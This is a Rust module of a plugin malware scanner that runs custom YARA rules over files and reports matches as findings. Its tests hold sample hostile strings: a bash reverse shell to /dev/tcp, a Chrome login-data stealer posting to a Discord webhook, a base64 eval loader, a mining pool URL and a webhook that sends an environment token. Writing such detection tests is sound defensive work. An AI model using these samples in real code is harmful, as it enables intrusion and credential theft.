//! Layer 3b: YARA rules written for this project, compiled once and run over every file of the plugin.

use std::time::Duration;

use crate::scan::rules::{Class, Finding};
use yara_x::{MetaValue, Rules};

const RULES: &str = include_str!("../../../rules/plugin-malware.yar");
const FILE_TIMEOUT: Duration = Duration::from_secs(10);

pub struct YaraEngine {
    rules: Rules,
}

/// First 12 hex digits of the sha256 of the rules: part of the scanner's version, so a change of the rules without a
/// version bump is not mistaken for the same scanner when records are reused.
pub fn rules_digest() -> String {
    use sha2::{Digest, Sha256};
    hex::encode(Sha256::digest(RULES.as_bytes()))
        .chars()
        .take(12)
        .collect()
}

impl YaraEngine {
    pub fn new() -> Result<Self, String> {
        let mut compiler = yara_x::Compiler::new();
        compiler
            .add_source(RULES)
            .map_err(|failure| format!("the YARA rules do not compile: {failure}"))?;
        Ok(Self {
            rules: compiler.build(),
        })
    }

    /// Findings of one file (`malware.pattern`). A scan that fails (timeout) is an error, so the record is incomplete.
    pub fn scan(&self, path: &str, data: &[u8]) -> Result<Vec<Finding>, String> {
        let mut scanner = yara_x::Scanner::new(&self.rules);
        scanner.set_timeout(FILE_TIMEOUT);
        let results = scanner
            .scan(data)
            .map_err(|failure| format!("YARA could not scan {path}: {failure}"))?;
        let mut findings = Vec::new();
        for rule in results.matching_rules() {
            let (mut class, mut description) = (Class::Block, String::new());
            for (key, value) in rule.metadata() {
                if let MetaValue::String(text) = value {
                    match key {
                        "class" if text == "review" => class = Class::Review,
                        "description" => description = text.to_owned(),
                        _ => {}
                    }
                }
            }
            findings.push(
                Finding::new(
                    "malware.pattern",
                    class,
                    format!("matches the rule `{}`: {description}", rule.identifier()),
                )
                .at(path, None),
            );
        }
        Ok(findings)
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
    use super::*;

    fn codes(path: &str, text: &str) -> Vec<(String, Class)> {
        YaraEngine::new()
            .unwrap()
            .scan(path, text.as_bytes())
            .unwrap()
            .into_iter()
            .map(|finding| {
                (
                    finding
                        .message
                        .split('`')
                        .nth(1)
                        .unwrap_or_default()
                        .to_owned(),
                    finding.class,
                )
            })
            .collect()
    }

    #[test]
    fn the_rules_compile_and_find_eicar() {
        let engine = YaraEngine::new().unwrap();
        let found = engine
            .scan("data.txt", &crate::scan::engine::testing::eicar())
            .unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].code, "malware.pattern");
        assert_eq!(found[0].class, Class::Block);
        assert_eq!(found[0].file.as_deref(), Some("data.txt"));
    }

    #[test]
    fn the_malware_patterns_match_and_plain_code_does_not() {
        let stealer = "const p = home + '/Google/Chrome/User Data/Default/Login Data'; const s = 'Local State'; fetch('https://discord.com/api/webhooks/1/x', {method:'POST'});";
        assert_eq!(
            codes("a.js", stealer),
            [(
                "graphrt_browser_credential_stealer".to_owned(),
                Class::Block
            )]
        );
        assert_eq!(
            codes("a.js", "eval(Buffer.from('ZG9uZQ==', 'base64').toString())"),
            [("graphrt_encoded_loader".to_owned(), Class::Block)]
        );
        assert_eq!(
            codes("a.js", "const pool = 'stratum+tcp://pool.example:3333';")[0].0,
            "graphrt_cryptominer"
        );
        assert_eq!(
            codes("a.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")[0].0,
            "graphrt_reverse_shell"
        );
        assert_eq!(
            codes(
                "a.js",
                "fetch('https://hooks.slack.com/services/T/B/x', {headers: {a: process.env.TOKEN}})"
            ),
            [("graphrt_webhook_in_code".to_owned(), Class::Review)]
        );
        assert!(
            codes(
                "index.mjs",
                "export default function run(input) { return JSON.stringify(input); }"
            )
            .is_empty()
        );
        assert!(
            codes(
                "README.md",
                "Login Data is a table in the Chrome profile; this plugin never reads it."
            )
            .is_empty()
        );
    }
}
